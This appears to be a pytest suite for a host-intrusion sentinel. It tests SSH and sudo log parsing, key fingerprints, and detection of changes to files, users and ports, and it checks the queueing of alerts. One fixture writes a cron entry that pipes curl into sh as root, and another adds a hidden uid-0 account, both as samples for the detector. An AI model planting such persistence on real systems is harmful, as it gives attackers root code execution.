"""Sentinella sull'host (sentinel/sentinella.py): lettura dei log, impronte delle chiavi, file, utenti, porte, giro
completo con coda degli eventi non consegnati."""
from __future__ import annotations

import base64
import importlib.util
import json
import shutil
import subprocess
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parents[1]
spec = importlib.util.spec_from_file_location("sentinella", ROOT / "sentinel" / "sentinella.py")
S = importlib.util.module_from_spec(spec)
spec.loader.exec_module(S)

KEY = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl valerio@pc"


def test_righe_ssh_sudo_su():
    assert S.parse_auth("sshd", "Accepted publickey for deploy from 20.1.2.3 port 5122 ssh2: ED25519 "
                                "SHA256:abcDEF123+/xyz") == ("ssh_login", {
                                    "user": "deploy", "ip": "20.1.2.3", "method": "publickey", "key": "SHA256:abcDEF123+/xyz",
                                    "keytype": "ED25519"})
    k, d = S.parse_auth("sshd-session", "Accepted password for root from 2001:db8::1 port 22 ssh2")
    assert k == "ssh_login" and d["method"] == "password" and d["ip"] == "2001:db8::1" and d["key"] == ""
    assert S.parse_auth("sshd", "Failed password for invalid user admin from 1.2.3.4 port 1 ssh2") == \
        ("ssh_fail", {"user": "admin", "ip": "1.2.3.4"})
    assert S.parse_auth("sshd", "Invalid user oracle from 5.6.7.8 port 4444")[0] == "ssh_fail"
    k, d = S.parse_auth("sudo", "deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/docker ps")
    assert k == "sudo" and d == {"user": "deploy", "as": "root", "cmd": "/usr/bin/docker ps", "tty": "pts/0"}
    k, d = S.parse_auth("sudo", "valerio : 3 incorrect password attempts ; TTY=pts/1 ; PWD=/ ; USER=root ; COMMAND=/bin/sh")
    assert k == "sudo" and d["cmd"] == "/bin/sh"
    assert S.parse_auth("su", "pam_unix(su:session): session opened for user root(uid=0) by valerio(uid=1000)") == \
        ("su", {"user": "valerio", "as": "root"})
    assert S.parse_auth("sshd", "Connection closed by 1.2.3.4 port 3 [preauth]") is None
    assert S.parse_auth("cron", "Accepted publickey for x from 1.1.1.1 port 1") is None


def test_righe_di_auth_log():
    assert S.syslog_split("Dec 19 10:00:01 vps sshd[123]: Accepted publickey for a from 1.2.3.4 port 1 ssh2") == \
        ("sshd", "Accepted publickey for a from 1.2.3.4 port 1 ssh2")
    assert S.syslog_split("2026-12-19T10:00:01.123456+01:00 vps sudo: deploy : TTY=pts/0 ; PWD=/ ; USER=root ; "
                          "COMMAND=/bin/ls")[0] == "sudo"


def test_impronta_come_ssh_keygen(tmp_path):
    fps = S.key_fingerprints("# commento\n" + KEY + "\ncommand=\"x\" " + KEY.replace("valerio@pc", "altro") + "\n")
    assert next(iter(fps.values())) in ("valerio@pc", "altro")
    blob = base64.b64decode(KEY.split()[1])
    import hashlib
    assert next(iter(fps)) == "SHA256:" + base64.b64encode(hashlib.sha256(blob).digest()).decode().rstrip("=")
    if shutil.which("ssh-keygen"):
        f = tmp_path / "k.pub"
        f.write_text(KEY + "\n")
        out = subprocess.run(["ssh-keygen", "-lf", str(f)], capture_output=True, text=True, check=True).stdout
        assert next(iter(fps)) in out


def test_file_critici(tmp_path):
    ak = tmp_path / "authorized_keys"
    ak.write_text("")
    env = tmp_path / "app.env"
    env.write_text("A=1")
    pats = [str(ak), str(env), str(tmp_path / "cron.d" / "*")]
    old = S.snapshot(pats)
    ak.write_text(KEY + "\n")
    env.write_text("A=2")
    (tmp_path / "cron.d").mkdir()
    (tmp_path / "cron.d" / "evil").write_text("* * * * * root curl x|sh")
    ev = {e["path"]: e for e in S.diff_files(old, S.snapshot(pats))}
    assert ev[str(ak)]["change"] == "modificato" and ev[str(ak)]["keys_added"][0]["comment"] == "valerio@pc"
    assert "AAAA" not in json.dumps(ev)                       # mai la chiave intera
    assert ev[str(env)]["secret"] is True
    assert ev[str(tmp_path / "cron.d" / "evil")]["change"] == "aggiunto"
    assert S.diff_files(old, old) == []


def test_utenti(tmp_path):
    p = tmp_path / "passwd"
    p.write_text("root:x:0:0:root:/root:/bin/bash\nvalerio:x:1000:1000::/home/valerio:/bin/bash\n")
    old = S.read_users(str(p))
    p.write_text(p.read_text() + "toor:x:0:0::/root:/bin/sh\nbackup2:x:1001:1001::/home/b:/bin/bash\n")
    kinds = sorted((e["kind"], e["user"]) for e in S.diff_users(old, S.read_users(str(p))))
    assert kinds == [("root_account", "toor"), ("user_added", "backup2"), ("user_added", "toor")]


def test_porte(tmp_path):
    (tmp_path / "tcp").write_text(
        "  sl  local_address rem_address   st\n"
        "   0: 00000000:0016 00000000:0000 0A 00000000:00000000\n"      # 0.0.0.0:22 in ascolto
        "   1: 0100007F:1F90 00000000:0000 0A 00000000:00000000\n"      # 127.0.0.1:8080
        "   2: 0100007F:1F91 0200007F:A000 01 00000000:00000000\n")     # connessione stabilita: no
    (tmp_path / "tcp6").write_text(
        "  sl  local_address rem_address st\n"
        "   0: 00000000000000000000000000000000:01BB 00000000000000000000000000000000:0000 0A x\n")
    (tmp_path / "udp").write_text("  sl  local rem st\n   0: 00000000:14E9 00000000:0000 07 x\n"
                                  "   1: 0100007F:0035 00000000:0000 07 x\n")
    assert S.listening(str(tmp_path)) == {"tcp 0.0.0.0:22", "tcp 127.0.0.1:8080", "tcp :::443", "udp 0.0.0.0:5353"}


def test_giro_completo_e_coda(tmp_path, monkeypatch):
    passwd = tmp_path / "passwd"
    passwd.write_text("root:x:0:0::/root:/bin/bash\n")
    proc = tmp_path / "proc"
    proc.mkdir()
    (proc / "tcp").write_text("h\n   0: 00000000:0016 00000000:0000 0A x\n")
    watched = tmp_path / "authorized_keys"
    watched.write_text("")
    auth = tmp_path / "auth.log"
    auth.write_text("")
    monkeypatch.setattr(S.shutil, "which", lambda name: None)       # niente journalctl né rkhunter
    sent, ok = [], [True]
    monkeypatch.setattr(S, "post", lambda url, token, payload: (sent.append(payload), ok[0])[1])
    monkeypatch.setattr(S, "WATCH", [str(watched)])

    class FileLog(S.AuthLog):
        def lines(self):
            return self._file(str(auth))

    s = S.Sentinel("https://x", "t" * 40, state_dir=tmp_path / "state", proc=str(proc), passwd=str(passwd))
    s.auth = FileLog(s.state)
    assert s.tick()
    assert [e["kind"] for e in sent[-1]["events"]] == ["baseline"]       # primo giro: solo la fotografia
    with auth.open("a") as f:
        f.write("Dec 19 10:00:01 vps sshd[1]: Failed password for root from 9.9.9.9 port 1 ssh2\n"
                "Dec 19 10:00:02 vps sshd[1]: Accepted publickey for root from 6.6.6.6 port 2 ssh2: ED25519 SHA256:zz\n")
    watched.write_text(KEY + "\n")
    (proc / "tcp").write_text("h\n   0: 00000000:0016 00000000:0000 0A x\n   1: 00000000:115C 00000000:0000 0A x\n")
    ok[0] = False                                                       # Alfred irraggiungibile
    assert not s.tick()
    kinds = sorted(e["kind"] for e in sent[-1]["events"])
    assert kinds == ["file_changed", "port_new", "ssh_login"]
    assert sent[-1]["stats"]["ssh_fail"] == 1 and sent[-1]["stats"]["fail_ips"] == {"9.9.9.9": 1}
    ok[0] = True
    assert s.tick()
    assert sorted(e["kind"] for e in sent[-1]["events"]) == kinds          # la coda è stata riconsegnata
    assert s.tick() and sent[-1]["events"] == []                         # e poi svuotata
    saved = json.loads((tmp_path / "state" / "state.json").read_text())
    assert saved["queue"] == [] and "files" in saved


def test_main_senza_token(monkeypatch, capsys):
    monkeypatch.setattr(S, "load_env", lambda *a: None)
    monkeypatch.delenv("SENTINEL_TOKEN", raising=False)
    monkeypatch.setenv("ALFRED_URL", "https://x")
    assert S.main() == 2


@pytest.mark.skipif(not shutil.which("bash"), reason="serve bash")
def test_install_script_sintassi():
    assert subprocess.run(["bash", "-n", str(ROOT / "sentinel" / "install.sh")], check=False).returncode == 0
